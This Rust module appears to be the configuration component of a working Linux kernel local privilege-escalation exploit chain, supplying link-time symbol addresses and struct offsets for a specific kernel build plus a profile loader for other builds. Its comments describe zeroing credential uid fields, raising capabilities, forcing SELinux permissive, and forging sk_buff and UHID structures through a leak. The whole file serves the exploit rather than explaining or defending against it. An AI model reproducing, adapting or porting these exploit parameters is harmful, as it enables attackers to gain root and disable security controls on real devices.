//! Per-kernel link-time constants for the 53361 chain.
//!
//! The defaults are the validated g142 (6.12.58) build.  A profile only
//! carries kernel data (symbol addresses, struct offsets, allocation sizes),
//! never another CVE's code path.  `--profile <path>` overrides the defaults.

use std::sync::OnceLock;

#[derive(Clone, Copy, Debug)]
pub struct Profile {
    /// Link-time UHID worker link sampled by the leak (function entry on KCFI).
    pub worker_cfi_link: u64,
    /// Alternate CFI/worker entry for builds whose leak lands elsewhere.
    pub worker_cfi_link_alt: u64,
    /// `struct selinux_state` link-time address (native permissive target).
    pub selinux_link: u64,
    /// `prepare_creds + 0x2c` link-time kmalloc call site (cred leak).
    pub cred_alloc_link: u64,
    /// Low 21 bits of the cred call site; 0 means use cred_alloc_link.
    pub cred_site_low21: u64,
    /// `sock_alloc_send_pskb + 0x6c` link-time kmalloc call site.
    pub skbdata_link: u64,
    /// Low 21 bits of the DGRAM data call site; 0 means wildcard (pid+req).
    pub skbdata_site_low21: u64,
    /// sizeof(struct cred) for this kernel (6.12: 184).
    pub cred_req: u64,
    /// Offset of the first 32-bit cred uid field the chain zeroes (0x28).
    pub cred_uid_off: u64,
    /// Offset of the fsuid field (0x34).
    pub cred_fsuid_off: u64,
    /// Offset whose +4 lands on the cap set the chain raises (0x44).
    pub cred_caps_off: u64,
    /// A readable link-time kernel address used as the fake shinfo target.
    pub target_link: u64,
    /// `struct uhid_device.waitq.head.next` offset (g142 0x1178).
    pub uhid_waitq_off: u64,
    /// `uhid_device.input_buf` report data offset (g142 0x56).
    pub uhid_input_data_off: u64,
    /// Base offset subtracted before converting a uhid offset to a 98499
    /// serial index: (off - base) / 4.  6.12/6.6 use 0x58; 6.18's
    /// input_buf moved 8 bytes lower and uses 0x50.
    pub uhid_read_base_off: u64,
    /// `uhid_device.worker` offset (6.12/6.6 0x2400, 6.18 0x23F0).
    pub uhid_worker_off: u64,
    /// `sk_buff.data` offset used by the fake read actor
    /// (6.12/6.18 0xE0, 6.6 0xD8).
    pub skb_data_off: u64,
    /// `sk_buff.head` offset (6.12/6.18 0xD8, 6.6 0xD0).
    pub skb_head_off: u64,
    /// `sk_buff.users` offset (6.12/6.18 0xEC, 6.6 0xE4).
    pub skb_users_off: u64,
}

impl Profile {
    pub const fn g142() -> Self {
        Self {
            worker_cfi_link: 0xffff_ffc0_80ea_55a4,
            worker_cfi_link_alt: 0,
            selinux_link: 0xffff_ffc0_827e_7a60,
            cred_alloc_link: 0xffff_ffc0_8019_35e4,
            cred_site_low21: 0,
            skbdata_link: 0xffff_ffc0_8014_3398,
            skbdata_site_low21: 0,
            cred_req: 0xb8,
            cred_uid_off: 0x28,
            cred_fsuid_off: 0x34,
            cred_caps_off: 0x44,
            target_link: 0xffff_ffc0_8263_3dec,
            uhid_waitq_off: 0x1178,
            uhid_input_data_off: 0x56,
            uhid_read_base_off: 0x58,
            uhid_worker_off: 0x2400,
            skb_data_off: 0xe0,
            skb_head_off: 0xd8,
            skb_users_off: 0xec,
        }
    }

    /// Parse a simple `key=value` profile.  Unknown keys are ignored so the
    /// 99491 profile files can be reused as a base.
    pub fn load(path: &str) -> Result<Self, String> {
        let text = std::fs::read_to_string(path)
            .map_err(|e| format!("read {path}: {e}"))?;
        let mut p = Self::g142();
        let mut saw_worker = false;
        for line in text.lines() {
            let line = line.trim();
            if line.is_empty() || line.starts_with('#') {
                continue;
            }
            let Some((k, v)) = line.split_once('=') else {
                continue;
            };
            let k = k.trim();
            let v = v.trim();
            let hex = || u64::from_str_radix(v.trim_start_matches("0x"), 16);
            match k {
                "worker_cfi_link" => {
                    p.worker_cfi_link = hex().map_err(|_| format!("bad {k}"))?;
                    saw_worker = true;
                }
                "worker_cfi_link_alt" => {
                    p.worker_cfi_link_alt = hex().map_err(|_| format!("bad {k}"))?;
                }
                // 99491 profiles call this worker_link.  For g142 it is the
                // same CFI entry; 53361-specific profiles should use the
                // explicit key above.
                "worker_link" if !saw_worker => {
                    p.worker_cfi_link = hex().map_err(|_| format!("bad {k}"))?;
                    saw_worker = true;
                }
                "worker_link_alt" => {
                    p.worker_cfi_link_alt = hex().map_err(|_| format!("bad {k}"))?;
                }
                "selinux_link" => {
                    p.selinux_link = hex().map_err(|_| format!("bad {k}"))?;
                }
                "cred_alloc_link" => {
                    p.cred_alloc_link = hex().map_err(|_| format!("bad {k}"))?;
                }
                "cred_site_low21" => {
                    p.cred_site_low21 = hex().map_err(|_| format!("bad {k}"))?;
                }
                "skbdata_link" => {
                    p.skbdata_link = hex().map_err(|_| format!("bad {k}"))?;
                }
                "skbdata_site_low21" => {
                    p.skbdata_site_low21 = hex().map_err(|_| format!("bad {k}"))?;
                }
                "cred_req" => {
                    p.cred_req = v.parse().map_err(|_| format!("bad {k}"))?;
                }
                "cred_uid_off" => {
                    p.cred_uid_off = hex().map_err(|_| format!("bad {k}"))?;
                }
                "cred_fsuid_off" => {
                    p.cred_fsuid_off = hex().map_err(|_| format!("bad {k}"))?;
                }
                "cred_caps_off" => {
                    p.cred_caps_off = hex().map_err(|_| format!("bad {k}"))?;
                }
                "target_link" => {
                    p.target_link = hex().map_err(|_| format!("bad {k}"))?;
                }
                "uhid_waitq_off" => {
                    p.uhid_waitq_off = hex().map_err(|_| format!("bad {k}"))?;
                }
                "uhid_input_data_off" => {
                    p.uhid_input_data_off = hex().map_err(|_| format!("bad {k}"))?;
                }
                "uhid_read_base_off" => {
                    p.uhid_read_base_off = hex().map_err(|_| format!("bad {k}"))?;
                }
                "uhid_worker_off" => {
                    p.uhid_worker_off = hex().map_err(|_| format!("bad {k}"))?;
                }
                "skb_data_off" => {
                    p.skb_data_off = hex().map_err(|_| format!("bad {k}"))?;
                }
                "skb_head_off" => {
                    p.skb_head_off = hex().map_err(|_| format!("bad {k}"))?;
                }
                "skb_users_off" => {
                    p.skb_users_off = hex().map_err(|_| format!("bad {k}"))?;
                }
                _ => {}
            }
        }
        Ok(p)
    }
}

static PROFILE: OnceLock<Profile> = OnceLock::new();

pub fn set(p: Profile) {
    let _ = PROFILE.set(p);
}

pub fn get() -> &'static Profile {
    PROFILE.get_or_init(Profile::g142)
}
